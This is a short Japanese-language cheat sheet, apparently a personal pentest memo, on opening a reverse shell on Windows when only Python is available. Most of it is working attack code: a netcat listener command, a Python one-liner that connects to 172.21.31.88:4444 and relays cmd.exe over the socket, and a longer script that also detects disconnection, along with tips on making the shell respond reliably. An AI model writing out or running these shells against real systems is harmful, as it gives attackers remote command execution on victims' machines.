# Windows で python だけが存在する場合の reverse shell

Windows はソケットの fd を stdio に直接差し替えられないため、`cmd.exe` を `subprocess.Popen` で起動し、送受信をスレッドで中継する。python2/3 でコードは同じ。

## 受信側（Kali）で待ち受け
```bash
nc -lvnp 4444
```
接続先に使う Kali の IP は WSL 再起動ごとに変わるので毎回確認する。
```bash
ip -4 addr show eth0
```

## 1行版（手軽）
```ps1
python -c "import socket,subprocess,threading;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(('172.21.31.88',4444));p=subprocess.Popen(['cmd.exe'],stdin=subprocess.PIPE,stdout=subprocess.PIPE,stderr=subprocess.STDOUT);threading.Thread(target=lambda:[(p.stdin.write(s.recv(1024)),p.stdin.flush()) for _ in iter(int,1)]).start();threading.Thread(target=lambda:[s.send(p.stdout.read(1)) for _ in iter(int,1)]).start()"
```
- **flush 必須**: 受信データを cmd に渡した直後に `p.stdin.flush()` を入れる。無いとコマンドがバッファに溜まり cmd が実行せず、接続はできるが `dir` 等が無反応になる。
- **欠点**: 切断検知が無いので、nc を落としても Windows 側の python が終了せず動き続ける（`s.recv` が空データを返し続けて無限ループ）。

## 切断検知つき版（nc を落とすと python も自動終了）
```python
import socket,subprocess,threading,os
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(('172.21.31.88',4444))
p=subprocess.Popen(['cmd.exe'],stdin=subprocess.PIPE,stdout=subprocess.PIPE,stderr=subprocess.STDOUT)
def s2p():
    while True:
        d=s.recv(1024)
        if not d: break
        p.stdin.write(d);p.stdin.flush()
    p.kill();os._exit(0)
def p2s():
    while True:
        b=p.stdout.read(1)
        if not b: break
        try: s.send(b)
        except: break
    os._exit(0)
threading.Thread(target=s2p).start();threading.Thread(target=p2s).start()
```
- **flush**: 1行版と同じく `p.stdin.flush()` が必要。
- **切断検知**: `s.recv` が空（`b''`）を返したら break → `p.kill()` で cmd.exe を落とし `os._exit(0)` でプロセス終了。nc を落とすと Windows 側 python も自動で終わる。
- ワンライナーでは `break` が書けないため関数化している。

## Tag

python, win, nc, reverse, リバース
